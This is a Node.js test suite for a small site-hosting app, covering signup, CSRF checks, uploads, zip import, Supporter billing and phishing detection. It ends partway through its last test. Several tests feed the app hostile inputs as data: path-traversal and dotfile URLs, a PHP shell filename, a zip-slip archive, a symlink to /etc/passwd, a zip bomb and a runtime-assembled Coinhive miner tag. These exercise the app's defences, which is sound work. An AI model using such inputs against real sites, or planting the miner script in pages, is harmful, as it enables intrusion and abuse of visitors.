const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const request = require('supertest');

// fresh data folder and config before the app loads
process.env.DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'puppypad-test-'));
process.env.BASE_URL = 'http://pad.test';
process.env.ADMIN_EMAILS = 'boss@example.com,fold@example.com,ban@example.com,delboss@example.com,queuemod@example.com';
process.env.SHOT_TOKEN = 'test-shot-token';
process.env.QUOTA_MB = '1';
process.env.MAX_FILE_MB = '1';
process.env.SUPPORTER_QUOTA_MB = '3';
process.env.SUPPORTER_MAX_FILE_MB = '2';
process.env.STRIPE_SECRET_KEY = 'sk_test_fake';
process.env.STRIPE_WEBHOOK_SECRET = 'whsec_test';
process.env.STRIPE_PRICE_ID = 'price_test';
process.env.STRIPE_PRICE_ID_ANNUAL = 'price_test_year';
delete process.env.SMTP_HOST;
delete process.env.TURNSTILE_SECRET_KEY;

const Stripe = require('stripe');
// without SMTP the app prints mail to the console; keep it so tests can follow the links
const mail = [];
const log = console.log;
console.log = (...a) => { const s = a.join(' '); if (s.startsWith('[mail not configured]')) mail.push(s); else log(...a); };

const app = require('../src/server');
const { fakeStripe } = require('./fake-stripe');
// Stripe's API is never called: the app gets an in-memory Stripe, and webhooks are signed for real
const fixedPrice = (unit_amount, interval) => ({
  active: true, currency: 'usd', billing_scheme: 'per_unit', unit_amount,
  recurring: { interval, interval_count: 1, usage_type: 'licensed' },
});
const stripe = fakeStripe({ prices: {
  price_test: fixedPrice(500, 'month'),
  price_test_year: fixedPrice(4800, 'year'),
} });
const { state: fake, calls: stripeCalls } = stripe;
app.setStripe(stripe);
const { db } = require('../src/db');
const U = require('../src/util');

// every request gets its own client IP so the per-IP rate limits stay out of the way
let ipN = 0;
const ip = () => `10.0.${(ipN >> 8) & 255}.${ipN++ & 255}`;
const req = (method, url, host = 'pad.test') => request(app)[method](url).set('Host', host).set('X-Forwarded-For', ip());
const lastLink = (kind) => mail.join('\n').match(new RegExp(`${kind}\\?token=([\\w-]+)`, 'g')).pop().split('=')[1];

async function signup(username, email) {
  return req('post', '/signup').type('form').send({ username, email, password: 'longpassword1', agree: '1' });
}
async function member(username, email = `${username}@example.com`) {
  await signup(username, email);
  const res = await req('get', `/verify?token=${lastLink('verify')}`);
  assert.equal(res.status, 302);
  const cookie = res.headers['set-cookie'][0].split(';')[0];
  const dash = await req('get', '/dashboard').set('Cookie', cookie);
  const csrf = dash.text.match(/name="_csrf" value="([^"]+)"/)[1];
  return { cookie, csrf };
}
// past the new-site wait and edited, so the Site is Listed (unless hidden); the rule itself is in test/listing.test.js
const makeListed = (...names) => { for (const n of names) db.prepare('UPDATE users SET created_at = ?, updates = MAX(updates, 1) WHERE username = ?').run(Date.now() - 25 * 3600000, n); };
const upload = (m, name, content) => req('post', '/dashboard/upload').set('Cookie', m.cookie)
  .field('_csrf', m.csrf).field('dir', '').attach('files', Buffer.from(content), name);

test('site names: DNS-safe, not reserved', () => {
  for (const ok of ['bob', 'my-pad', 'a1b']) assert.ok(U.validUsername(ok), ok);
  for (const bad of ['ab', '-bob', 'bob-', 'b--b', 'Bob', 'admin', 'www', 'mail', 'send', 'a'.repeat(31), 'bob.x']) assert.ok(!U.validUsername(bad), bad);
});

test('member paths cannot escape the site folder', () => {
  assert.equal(U.safeRel('pics/a.png'), 'pics/a.png');
  for (const bad of ['../x.html', 'a/../../x.html', '.env', 'x.php', '_hw/x.html', 'a/b/c/d/e/f/g.html', '']) assert.equal(U.safeRel(bad), null, bad);
});

test('phishing signals', () => {
  assert.deepEqual(U.phishSignals('<title>My dog</title><input type="text">'), []);
  assert.deepEqual(U.phishSignals('<input type="password">'), ['password field']);
  assert.deepEqual(U.phishSignals('<input autocomplete="cc-number">'), ['card field']);
  assert.deepEqual(U.phishSignals('<title>PayPal - Log in</title>'), ['"PayPal" in title']);
  // forms and titles built by script
  assert.deepEqual(U.phishSignals("const i = document.createElement('input'); i.type = 'password';"), ['password field']);
  assert.deepEqual(U.phishSignals('i.setAttribute("type", "password")'), ['password field']);
  assert.deepEqual(U.phishSignals("document.title = 'Netflix sign in'"), ['"Netflix" in title']);
  // Assembled at runtime: the literal miner embed tag trips antivirus scanners (Windows Defender quarantines this file).
  const miner = ['<script src="https://coin', 'hive.com/lib/coin', 'hive.min.js"></script>'].join('');
  assert.deepEqual(U.phishSignals(miner), ['crypto-miner script']);
  assert.deepEqual(U.phishSignals("const pw = 'type your password here';"), []);
});

test('admin comes from a confirmed email in ADMIN_EMAILS, not from a site name', async () => {
  const boss = await member('boss', 'boss@example.com');
  assert.equal((await req('get', '/admin').set('Cookie', boss.cookie)).status, 200);
  const other = await member('notboss');
  assert.equal((await req('get', '/admin').set('Cookie', other.cookie)).status, 404);
});

test('state-changing forms need the CSRF token and our own Origin', async () => {
  const m = await member('csrf-check');
  const noToken = await req('post', '/dashboard/tagline').set('Cookie', m.cookie).type('form').send({ tagline: 'x' });
  assert.equal(noToken.status, 403);
  const crossSite = await req('post', '/dashboard/tagline').set('Cookie', m.cookie).set('Origin', 'http://evil.pad.test').type('form').send({ _csrf: m.csrf, tagline: 'x' });
  assert.equal(crossSite.status, 403);
  const ok = await req('post', '/dashboard/tagline').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, tagline: 'x' });
  assert.equal(ok.status, 302);
});

test('uploads are served on the member subdomain, with type and quota limits', async () => {
  const m = await member('uploader');
  assert.equal((await upload(m, 'hello.html', '<h1>hi</h1>')).status, 200);
  const page = await req('get', '/hello.html', 'uploader.pad.test');
  assert.equal(page.status, 200);
  assert.equal(page.text, '<h1>hi</h1>');

  const php = await upload(m, 'shell.php', '<?php');
  assert.match(php.text, /Skipped: shell\.php/);
  assert.equal((await req('get', '/shell.php', 'uploader.pad.test')).status, 404);

  // quota is 1 MB: the second 600 KB file does not fit
  await upload(m, 'a.txt', 'x'.repeat(600 * 1024));
  assert.match((await upload(m, 'b.txt', 'x'.repeat(600 * 1024))).text, /over your 1 MB limit/);
});

test('member sites refuse dotfiles and traversal', async () => {
  for (const p of ['/.env', '/%2e%2e/puppypad.db', '/..%2f..%2fpuppypad.db', '/x/../../puppypad.db']) {
    assert.equal((await req('get', p, 'uploader.pad.test')).status, 404, p);
  }
});

test('unknown and unconfirmed sites 404, banned sites 410', async () => {
  assert.equal((await req('get', '/', 'nobody-here.pad.test')).status, 404);
  await signup('unconfirmed', 'unconfirmed@example.com');
  assert.equal((await req('get', '/', 'unconfirmed.pad.test')).status, 404);

  await member('baddog');
  const boss = { cookie: (await req('post', '/login').type('form').send({ username: 'boss', password: 'longpassword1' })).headers['set-cookie'][0].split(';')[0] };
  boss.csrf = (await req('get', '/admin').set('Cookie', boss.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  await req('post', '/admin/ban').set('Cookie', boss.cookie).type('form').send({ _csrf: boss.csrf, site: 'baddog', action: 'ban', reason: 'test' });
  assert.equal((await req('get', '/', 'baddog.pad.test')).status, 410);

  // taken down, the member can't edit, but can still look after their account: change the password or delete it
  const back = await req('post', '/login').type('form').send({ username: 'baddog', password: 'longpassword1' });
  const m = { cookie: back.headers['set-cookie'][0].split(';')[0] };
  m.csrf = (await req('get', '/dashboard').set('Cookie', m.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  const send = (url, body) => req('post', url).set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...body });
  assert.equal((await send('/dashboard/tagline', { tagline: 'x' })).headers.location, '/dashboard');
  const pw = await send('/account/password', { password: 'longpassword1', new_password: 'longpassword2', confirm_password: 'longpassword2' });
  assert.match(pw.headers.location, /Password%20changed/);
  assert.match((await send('/dashboard/delete-account', { password: 'longpassword2' })).text, /Account deleted/);
  assert.equal(db.prepare("SELECT 1 FROM users WHERE username = 'baddog'").get(), undefined);
});

test('a deleted site name is held, a reserved one is refused', async () => {
  const m = await member('goner');
  const del = await req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' });
  assert.match(del.text, /Account deleted/);
  assert.equal((await req('get', '/', 'goner.pad.test')).status, 404);
  assert.match((await signup('goner', 'someone-else@example.com')).text, /That site name is taken/);
  assert.match((await signup('admin', 'admin-wannabe@example.com')).text, /not available/);
});

test('members change their password from their profile page', async () => {
  const m = await member('pwdog');
  const other = { cookie: (await req('post', '/login').type('form').send({ username: 'pwdog', password: 'longpassword1' })).headers['set-cookie'][0].split(';')[0] };
  const page = await req('get', '/site/pwdog').set('Cookie', m.cookie);
  assert.match(page.text, /action="\/account\/password"/);
  assert.doesNotMatch((await req('get', '/site/pwdog')).text, /Change password/);
  const change = (body) => req('post', '/account/password').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, ...body });
  assert.match((await change({ password: 'wrongpassword', new_password: 'newpassword22', confirm_password: 'newpassword22' })).text, /current password is wrong/);
  assert.match((await change({ password: 'longpassword1', new_password: 'newpassword22', confirm_password: 'newpassword23' })).text, /do not match/);
  assert.match((await change({ password: 'longpassword1', new_password: 'short', confirm_password: 'short' })).text, /at least 10 characters/);
  assert.match((await change({ password: 'longpassword1', new_password: 'longpassword1', confirm_password: 'longpassword1' })).text, /has to be different/);
  assert.doesNotMatch((await req('get', '/site/pwdog?ok=Password%20changed.')).text, /Password changed/);
  const ok = await change({ password: 'longpassword1', new_password: 'newpassword22', confirm_password: 'newpassword22' });
  assert.equal(ok.status, 302);
  assert.match((await req('get', ok.headers.location).set('Cookie', m.cookie)).text, /Password changed/);
  assert.equal((await req('get', '/dashboard').set('Cookie', m.cookie)).status, 200); // this session stays
  assert.equal((await req('get', '/dashboard').set('Cookie', other.cookie)).status, 302); // the other one is logged out
  assert.equal((await req('post', '/login').type('form').send({ username: 'pwdog', password: 'longpassword1' })).status, 401);
  assert.equal((await req('post', '/login').type('form').send({ username: 'pwdog', password: 'newpassword22' })).status, 302);
});

test('pages that look like phishing are flagged once for review', async () => {
  const m = await member('fishy');
  const save = (content) => req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'login.html', content });
  await save('<title>Hello</title>');
  assert.equal(db.prepare("SELECT COUNT(*) n FROM reports WHERE site = 'fishy'").get().n, 0);
  await save('<title>PayPal</title><input type="password">');
  await save('<title>PayPal</title><input type="password" name="pw">');
  const rows = db.prepare("SELECT * FROM reports WHERE site = 'fishy'").all();
  assert.equal(rows.length, 1);
  assert.equal(rows[0].reason, 'Auto-flag');
  assert.match(rows[0].details, /login\.html: password field, "PayPal" in title/);
  assert.equal((await req('get', '/login.html', 'fishy.pad.test')).status, 200); // flagged, not taken down
});

test('scripts are scanned too', async () => {
  const m = await member('sneaky');
  await req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'app.js', content: "f.innerHTML = '<input type=\"password\">';" });
  const rows = db.prepare("SELECT * FROM reports WHERE site = 'sneaky'").all();
  assert.equal(rows.length, 1);
  assert.match(rows[0].details, /app\.js: password field/);
});

test('signup captcha: Turnstile verdict decides, and an unreachable Cloudflare refuses', async () => {
  const realFetch = globalThis.fetch;
  process.env.TURNSTILE_SECRET_KEY = 'test-secret';
  const sent = [];
  const verdict = (success) => { globalThis.fetch = async (url, opts) => { sent.push([url, String(opts.body)]); return { json: async () => ({ success }) }; }; };
  try {
    const form = (username) => req('post', '/signup').type('form')
      .send({ username, email: `${username}@example.com`, password: 'longpassword1', agree: '1', 'cf-turnstile-response': 'tok123' });
    verdict(false);
    const rejected = await form('robot');
    assert.match(rejected.text, /human/);
    assert.doesNotMatch(rejected.text, /aria-invalid="true"/);
    verdict(true);
    assert.match((await form('human')).text, /Check your email/);
    assert.equal(sent[1][0], 'https://challenges.cloudflare.com/turnstile/v0/siteverify');
    assert.match(sent[1][1], /secret=test-secret&response=tok123/);
    globalThis.fetch = async () => { throw new Error('offline'); };
    assert.match((await form('offline')).text, /human/);
  } finally {
    globalThis.fetch = realFetch;
    delete process.env.TURNSTILE_SECRET_KEY;
  }
});

const yazl = require('yazl');
function makeZip(entries) {
  const z = new yazl.ZipFile();
  for (const [name, content, opts] of entries) z.addBuffer(Buffer.from(content), name, opts);
  z.end();
  return new Promise((resolve) => { const parts = []; z.outputStream.on('data', (c) => parts.push(c)).on('end', () => resolve(Buffer.concat(parts))); });
}
const importZip = (m, buf, dir = '') => req('post', '/dashboard/import').set('Cookie', m.cookie)
  .field('_csrf', m.csrf).field('dir', dir).attach('zip', buf, 'site.zip');

test('zip import unpacks a site, dropping its wrapping folder and OS junk', async () => {
  const m = await member('zipper');
  const res = await importZip(m, await makeZip([
    ['mysite/index.html', '<h1>moved in</h1>'],
    ['mysite/pics/dog.gif', 'GIF89a'],
    ['mysite/.DS_Store', 'junk'],
    ['__MACOSX/mysite/._index.html', 'junk'],
    ['mysite/shell.php', '<?php'],
  ]));
  assert.match(res.text, /Imported 2 files/);
  assert.match(res.text, /Skipped: shell\.php \(name or file type not allowed\)/);
  assert.doesNotMatch(res.text, /DS_Store|MACOSX/);
  assert.equal((await req('get', '/', 'zipper.pad.test')).text, '<h1>moved in</h1>');
  assert.equal((await req('get', '/pics/dog.gif', 'zipper.pad.test')).status, 200);

  await importZip(m, await makeZip([['about.html', 'old about']]), 'old');
  assert.equal((await req('get', '/old/about.html', 'zipper.pad.test')).text, 'old about');
});

test('zip import refuses traversal, links, oversized files and non-zips', async () => {
  const m = await member('zip-attack');
  // yazl won't write a ../ name, so write a same-length name and patch both copies of it in the archive
  const evil = Buffer.from((await makeZip([['xx/evil.html', 'pwned']])).toString('latin1').replaceAll('xx/evil.html', '../evil.html'), 'latin1');
  assert.match((await importZip(m, evil)).text, /could not be read.*Nothing was imported/);
  assert.equal(fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'evil.html')), false);

  const res = await importZip(m, await makeZip([
    ['ok.html', 'fine'],
    ['link.html', '/etc/passwd', { mode: 0o120777 }],
    ['bomb.txt', Buffer.alloc(2 * 1048576)], // 2 MB of zeros squeezes to a few KB; the per-file limit here is 1 MB
  ]));
  assert.match(res.text, /Imported 1 file\b/);
  assert.match(res.text, /link\.html \(link\)/);
  assert.match(res.text, /bomb\.txt \(too big\)/);

  assert.match((await importZip(m, Buffer.from('not a zip at all'))).text, /could not be read/);

  // a refused file must not use up the unpacked-size budget meant for the files that get saved
  const fair = await importZip(m, await makeZip([['big.php', Buffer.alloc(1048576)], ['fair.html', 'still here']]));
  assert.match(fair.text, /Imported 1 file\b/);
  assert.match(fair.text, /big\.php \(name or file type not allowed\)/);

  // folders and junk count toward the entry limit too
  const z = new yazl.ZipFile();
  for (let i = 0; i <= 2000; i++) z.addEmptyDirectory(`d${i}/`);
  z.end();
  const many = await new Promise((resolve) => { const parts = []; z.outputStream.on('data', (c) => parts.push(c)).on('end', () => resolve(Buffer.concat(parts))); });
  assert.match((await importZip(m, many)).text, /more than 2000 files/);
});

test('rules page carries the terms; /terms points at it', async () => {
  const res = await req('get', '/rules');
  assert.equal(res.status, 200);
  for (const s of ['Rules and terms', 'Copyright complaints', 'penalty of perjury', 'abuse@pad.test']) assert.ok(res.text.includes(s), s);
  assert.ok(!res.text.includes('Edit this page in src/views.js'));
  const t = await req('get', '/terms');
  assert.equal(t.status, 301);
  assert.equal(t.headers.location, '/rules');
});

test('signup offers starter layouts and writes the one picked', async () => {
  const form = await req('get', '/signup');
  for (const id of ['sky', 'shrine', 'notebook', 'arcade']) assert.match(form.text, new RegExp(`name="starter" value="${id}"`));
  assert.match(form.text, /value="sky" checked/);

  await req('post', '/signup').type('form').send({ username: 'diarist', email: 'diarist@example.com', password: 'longpassword1', agree: '1', starter: 'notebook' });
  const page = fs.readFileSync(path.join(process.env.DATA_DIR, 'sites', 'diarist', 'index.html'), 'utf8');
  assert.match(page, /diarist's Notebook/);
  assert.match(page, /webring\/next\?from=diarist/);
  assert.doesNotMatch(page, /\{\{/);

  // anything unknown falls back to the classic
  await req('post', '/signup').type('form').send({ username: 'oddball', email: 'oddball@example.com', password: 'longpassword1', agree: '1', starter: '../../etc/passwd' });
  assert.match(fs.readFileSync(path.join(process.env.DATA_DIR, 'sites', 'oddball', 'index.html'), 'utf8'), /oddball's Pad/);
});

test('the public Supporter offer is discoverable and signup only preselects a valid frequency', async () => {
  const home = await req('get', '/');
  assert.match(home.text, /href="\/support">Supporter/);
  const offer = await req('get', '/support');
  assert.equal(offer.status, 200);
  assert.match(offer.text, /3 MB of space and files up to 2 MB/);
  assert.match(offer.text, /USD\s+5\.00 \/ month/);
  assert.match(offer.text, /USD\s+48\.00 \/ year/);
  assert.match(offer.text, /\/rules#supporter-terms/);
  assert.match(offer.text, /href="\/login"/);
  assert.doesNotMatch(offer.text, /Your pad now|Manage billing|name="_csrf"/);

  for (const key of ['monthly', 'annual']) {
    const url = `/signup?plan=${key}`;
    assert.ok(offer.text.includes(`href="${url}"`));
    assert.match((await req('get', url)).text, new RegExp(`name="plan" value="${key}" checked`));
  }
  for (const url of ['/signup', '/signup?plan=unknown', '/signup?plan=annual&plan=monthly']) {
    const form = await req('get', url);
    assert.match(form.text, /name="plan" value="free" checked/);
    assert.match(form.text, /USD\s+5\.00 \/ month/);
    assert.match(form.text, /USD\s+48\.00 \/ year/);
    assert.match(form.text, /href="\/support">About Supporter/);
  }
  for (const [method, url] of [['get', '/dashboard/support'], ['post', '/dashboard/support'], ['post', '/dashboard/support/portal']]) {
    assert.equal((await req(method, url)).headers.location, '/login');
  }
  assert.equal((await req('get', '/dashboard/support/portal')).status, 404);
});

function assertSignupField(res, field, hint = '') {
  const invalid = res.text.match(/<input[^>]+aria-invalid="true"[^>]*>/g) || [];
  assert.equal(invalid.length, 1);
  assert.match(invalid[0], new RegExp(`name="${field}"`));
  assert.ok(invalid[0].includes(`aria-describedby="${hint ? hint + ' ' : ''}signup-error"`));
  assert.match(res.text, /<p class="err" role="alert" id="signup-error">/);
  return invalid[0];
}

test('signup marks only the field that failed validation', async () => {
  const details = { username: 'field-check', email: 'field-check@example.com', password: 'longpassword1', agree: '1' };
  const send = (fields, address = ip()) => req('post', '/signup').set('X-Forwarded-For', address)
    .type('form').send({ ...details, ...fields });

  assert.equal((await send({})).status, 200);
  for (const [fields, field, message] of [
    [{ username: 'a!' }, 'username', /site name is not available/],
    [{ username: 'field-check', email: 'different@example.com' }, 'username', /site name is taken/],
    [{ username: 'new-field-check', email: 'bad-email' }, 'email', /email address does not look right/],
    [{ username: 'new-field-check' }, 'email', /email already has a site/],
    [{ password: 'tiny-pass' }, 'password', /Use a password/],
    [{ agree: '' }, 'agree', /accept the rules/],
  ]) {
    const res = await send(fields);
    assert.equal(res.status, 400);
    assert.match(res.text, message);
    const input = assertSignupField(res, field, field === 'agree' ? '' : `${field}-hint`);
    if (field === 'password') {
      assert.doesNotMatch(input, /\bvalue=/);
      assert.ok(!res.text.includes(fields.password));
    } else if (field === 'agree') {
      assert.doesNotMatch(input, /\bchecked\b/);
    } else {
      assert.ok(input.includes(`value="${fields[field] ?? details[field]}"`));
    }
  }

  const address = ip();
  for (let i = 0; i < 5; i++) assert.equal((await send({ username: 'a!' }, address)).status, 400);
  const limited = await send({ username: 'a!' }, address);
  assert.equal(limited.status, 429);
  assert.match(limited.text, /Too many signups/);
  assert.doesNotMatch(limited.text, /aria-invalid="true"/);
});

test('a signup keeps its Supporter selection on validation errors and rejects unavailable choices', async () => {
  const details = { username: 'signup-options', email: 'signup-options@example.com', agree: '1', starter: 'notebook' };
  const send = (fields) => req('post', '/signup').type('form').send({ ...details, ...fields });
  const invalid = await send({ password: 'short', plan: 'annual' });
  assert.equal(invalid.status, 400);
  assert.match(invalid.text, /name="plan" value="annual" checked/);
  assert.match(invalid.text, /USD\s+48\.00 \/ year/);
  assert.match(invalid.text, /name="starter" value="notebook" checked/);
  assert.match(invalid.text, /name="agree" value="1" checked/);
  const messages = mail.length;
  const unavailable = await send({ password: 'longpassword1', plan: 'unavailable' });
  assert.equal(unavailable.status, 400);
  assert.match(unavailable.text, /That Supporter plan is unavailable/);
  assert.doesNotMatch(unavailable.text, /aria-invalid="true"/);
  assert.match(unavailable.text, /name="plan" value="free" checked/);
  assert.equal(mail.length, messages);

  assert.equal((await send({ password: 'longpassword1', plan: 'free' })).status, 200);
  const confirmed = await req('get', `/verify?token=${lastLink('verify')}&plan=annual`);
  assert.equal(confirmed.headers.location, '/dashboard');
});

test('a failed Stripe price lookup leaves Free signup usable and shows the other price', async () => {
  app.setStripe(fakeStripe({ prices: { price_test_year: fixedPrice(4800, 'year') } }));
  try {
    const form = await req('get', '/signup');
    assert.equal(form.status, 200);
    assert.match(form.text, /name="plan" value="free" checked/);
    assert.match(form.text, /Price temporarily unavailable/);
    assert.match(form.text, /USD\s+48\.00 \/ year/);
    assert.equal((await signup('no-monthly-price', 'no-monthly-price@example.com')).status, 200);
    const confirmed = await req('get', `/verify?token=${lastLink('verify')}`);
    assert.equal(confirmed.headers.location, '/dashboard');
  } finally {
    app.setStripe(stripe);
  }
});

test('a resent confirmation carries the signup plan into a new browser without opening checkout', async () => {
  const username = 'resend-support';
  const password = 'longpassword1';
  const details = { username, password, email: `${username}@example.com`, agree: '1', plan: 'monthly' };
  assert.equal((await req('post', '/signup').type('form').send(details)).status, 200);
  const old = lastLink('verify');
  assert.equal((await req('post', '/login').type('form').send({ username, password })).status, 200);
  const fresh = lastLink('verify');
  assert.notEqual(old, fresh);
  assert.equal((await req('get', `/verify?token=${old}`)).status, 400);

  const calls = stripeCalls.length;
  const confirmed = await req('get', `/verify?token=${fresh}&plan=annual`);
  assert.equal(confirmed.headers.location, '/dashboard/support');
  const cookie = confirmed.headers['set-cookie'][0].split(';')[0];
  const repeat = await req('get', `/verify?token=${fresh}`);
  assert.equal(repeat.status, 400);
  assert.equal(repeat.headers['set-cookie'], undefined);
  const page = await req('get', confirmed.headers.location).set('Cookie', cookie);
  assert.match(page.text, /You chose monthly support at signup/);
  assert.match(page.text, /USD\s+5\.00 \/ month/);
  assert.match(page.text, /name="plan" value="monthly"><button>Continue to Stripe/);
  assert.match(page.text, /href="\/dashboard">Go to my pad/);
  assert.doesNotMatch(page.text, /You are a supporter until|Manage billing/);
  assert.equal((await req('get', '/', `${username}.pad.test`)).status, 200);
  assert.equal(stripeCalls.length, calls);

  const csrf = page.text.match(/name="_csrf" value="([^"]+)"/)[1];
  const submit = (plan, token = csrf) => req('post', '/dashboard/support').set('Cookie', cookie).type('form').send({ plan, _csrf: token });
  assert.equal((await submit('monthly', '')).status, 403);
  assert.equal((await submit('unavailable')).status, 400);
  assert.equal(stripeCalls.length, calls);
  fake.fail = true;
  try {
    const failed = await submit('monthly');
    assert.equal(failed.status, 502);
    assert.match(failed.text, /You chose monthly support at signup/);
  } finally {
    fake.fail = false;
  }
  assert.equal((await submit('monthly')).status, 303);
  const checkout = stripeCalls.at(-1);
  assert.deepEqual(checkout.line_items, [{ price: 'price_test', quantity: 1 }]);
  const canceled = await req('get', new URL(checkout.cancel_url).pathname).set('Cookie', cookie);
  assert.match(canceled.text, /You chose monthly support at signup/);
  assert.doesNotMatch(canceled.text, /You are a supporter until/);
  assert.equal((await req('get', '/dashboard').set('Cookie', cookie)).status, 200);
});

test('starter previews render with stand-ins for the counter and guestbook', async () => {
  for (const id of ['sky', 'shrine', 'notebook', 'arcade']) {
    const res = await req('get', `/starters/${id}`);
    assert.equal(res.status, 200, id);
    assert.match(res.text, /yourname/);
    assert.doesNotMatch(res.text, /\/_hw\//);
    assert.doesNotMatch(res.text, /\{\{/);
  }
  assert.equal((await req('get', '/starters/nope')).status, 404);
  assert.equal((await req('get', '/starters/hasOwnProperty')).status, 404);
});

test('a missing front page is spotted, and any starter can bring one back', async () => {
  const m = await member('phoenix');
  const index = path.join(process.env.DATA_DIR, 'sites', 'phoenix', 'index.html');
  const pick = (starter, extra = {}) => req('post', '/dashboard/starter').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, starter, ...extra });
  let dash = await req('get', '/dashboard').set('Cookie', m.cookie);
  assert.doesNotMatch(dash.text, /no front page/);
  assert.match(dash.text, /Start over with a starter/);

  // an existing page is only replaced after a confirm
  fs.writeFileSync(index, 'my own page');
  let res = await pick('arcade');
  assert.equal(res.status, 200);
  assert.match(res.text, /Replace your front page\?/);
  assert.equal(fs.readFileSync(index, 'utf8'), 'my own page');
  res = await pick('arcade', { confirm: '1' });
  assert.equal(res.status, 302);
  assert.match(fs.readFileSync(index, 'utf8'), /phoenix/);
  assert.doesNotMatch(fs.readFileSync(index, 'utf8'), /my own page|\{\{/);

  // renamed away: the dashboard says so and offers every starter, and no confirm is needed
  fs.renameSync(index, path.join(path.dirname(index), 'home.html'));
  dash = await req('get', '/dashboard').set('Cookie', m.cookie);
  assert.match(dash.text, /no front page/);
  for (const id of ['sky', 'shrine', 'notebook', 'arcade']) assert.match(dash.text, new RegExp(`name="starter" value="${id}"`));
  res = await pick('notebook');
  assert.equal(res.status, 302);
  assert.match(fs.readFileSync(index, 'utf8'), /phoenix's Notebook/);
  assert.ok(fs.existsSync(path.join(path.dirname(index), 'home.html')));
  assert.doesNotMatch((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /no front page/);

  // a starter is not an edit, so it does not list a new site
  assert.equal(db.prepare("SELECT updates FROM users WHERE username = 'phoenix'").get().updates, 0);
  assert.equal((await pick('../../etc/passwd', { confirm: '1' })).status, 400);
  assert.equal((await req('post', '/dashboard/starter').set('Cookie', m.cookie).type('form').send({ starter: 'sky', confirm: '1' })).status, 403);
});

test('restoring a starter respects the file cap and the storage quota, and a refusal changes nothing', async () => {
  const m = await member('tightfit');
  const dir = path.join(process.env.DATA_DIR, 'sites', 'tightfit');
  const index = path.join(dir, 'index.html');
  const pick = (starter) => req('post', '/dashboard/starter').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, starter, confirm: '1' });
  // over quota: a big file leaves no room for a new front page, and none is written
  fs.unlinkSync(index);
  fs.writeFileSync(path.join(dir, 'big.txt'), Buffer.alloc(1048576 - 100));
  app.forgetUsage('tightfit');
  let res = await pick('sky');
  assert.equal(res.status, 400);
  assert.match(res.text, /over your 1 MB limit/);
  assert.ok(!fs.existsSync(index));
  // replacing a page near quota is refused too, and the old page stays as it was
  fs.writeFileSync(index, 'mine');
  app.forgetUsage('tightfit');
  res = await pick('arcade');
  assert.equal(res.status, 400);
  assert.equal(fs.readFileSync(index, 'utf8'), 'mine');
  fs.unlinkSync(path.join(dir, 'big.txt'));
  // at the file cap a missing front page can't be added, but a replacement still works
  fs.unlinkSync(index);
  for (let i = 0; i < 2000; i++) fs.writeFileSync(path.join(dir, `f${i}.txt`), 'x');
  app.forgetUsage('tightfit');
  res = await pick('sky');
  assert.equal(res.status, 400);
  assert.match(res.text, /2000 files/);
  assert.ok(!fs.existsSync(index));
  fs.renameSync(path.join(dir, 'f0.txt'), index);
  app.forgetUsage('tightfit');
  assert.equal((await pick('sky')).status, 302);
  assert.match(fs.readFileSync(index, 'utf8'), /tightfit's Pad/);
});

test('housekeeping erases report and guestbook IPs after 90 days', () => {
  const old = Date.now() - 91 * 86400000;
  const owner = db.prepare("INSERT INTO users (username, email, pw_hash, verified, created_at, updated_at) VALUES ('iptest', 'iptest@example.com', 'x', 1, ?, ?)").run(old, old).lastInsertRowid;
  const gbOld = db.prepare("INSERT INTO guestbook (user_id, name, message, ip, created_at) VALUES (?, 'a', 'hi', '10.0.0.1', ?)").run(owner, old).lastInsertRowid;
  const rpOld = db.prepare("INSERT INTO reports (site, site_id, reason, details, ip, created_at) VALUES ('iptest', ?, 'Spam', 'x', '10.0.0.3', ?)").run(owner, old).lastInsertRowid;
  const rpNew = db.prepare("INSERT INTO reports (site, site_id, reason, details, ip, created_at) VALUES ('iptest', ?, 'Spam', 'x', '10.0.0.4', ?)").run(owner, Date.now()).lastInsertRowid;
  app.housekeeping();
  assert.equal(db.prepare('SELECT ip FROM reports WHERE id = ?').get(rpOld).ip, null);
  assert.equal(db.prepare('SELECT ip FROM reports WHERE id = ?').get(rpNew).ip, '10.0.0.4');
  assert.equal(db.prepare('SELECT ip FROM guestbook WHERE id = ?').get(gbOld).ip, null); // the guestbook's sweep runs too (test/guestbook.test.js)
});

test('clean URLs: /about serves about.html unless something called about exists', async () => {
  const m = await member('clean');
  await upload(m, 'about.html', 'about page');
  assert.equal((await req('get', '/about', 'clean.pad.test')).text, 'about page');
  assert.equal((await req('get', '/about.html', 'clean.pad.test')).text, 'about page');
  assert.equal((await req('get', '/about/', 'clean.pad.test')).status, 404);
  assert.equal((await req('get', '/nothing', 'clean.pad.test')).status, 404);
  assert.equal((await req('get', '/.env', 'clean.pad.test')).status, 404);
  // a folder of the same name wins, as it always did
  await importZip(m, await makeZip([['index.html', 'folder page']]), 'about');
  assert.equal((await req('get', '/about', 'clean.pad.test')).status, 301);
  assert.equal((await req('get', '/about/', 'clean.pad.test')).text, 'folder page');
});

test('members download their whole site as one zip', async () => {
  const m = await member('packer');
  await importZip(m, await makeZip([['index.html', '<h1>home</h1>'], ['pics/dog.gif', 'GIF89a']]));
  const res = await req('get', '/dashboard/download').set('Cookie', m.cookie).buffer(true).parse((r, cb) => {
    const chunks = []; r.on('data', (c) => chunks.push(c)); r.on('end', () => cb(null, Buffer.concat(chunks)));
  });
  assert.equal(res.status, 200);
  assert.equal(res.headers['content-type'], 'application/zip');
  assert.match(res.headers['content-disposition'], /attachment; filename="packer-\d{4}-\d{2}-\d{2}\.zip"/);
  const { readZip } = require('../src/zip');
  const { files } = await readZip(res.body, { maxFileBytes: 1e6, maxTotalBytes: 1e7 });
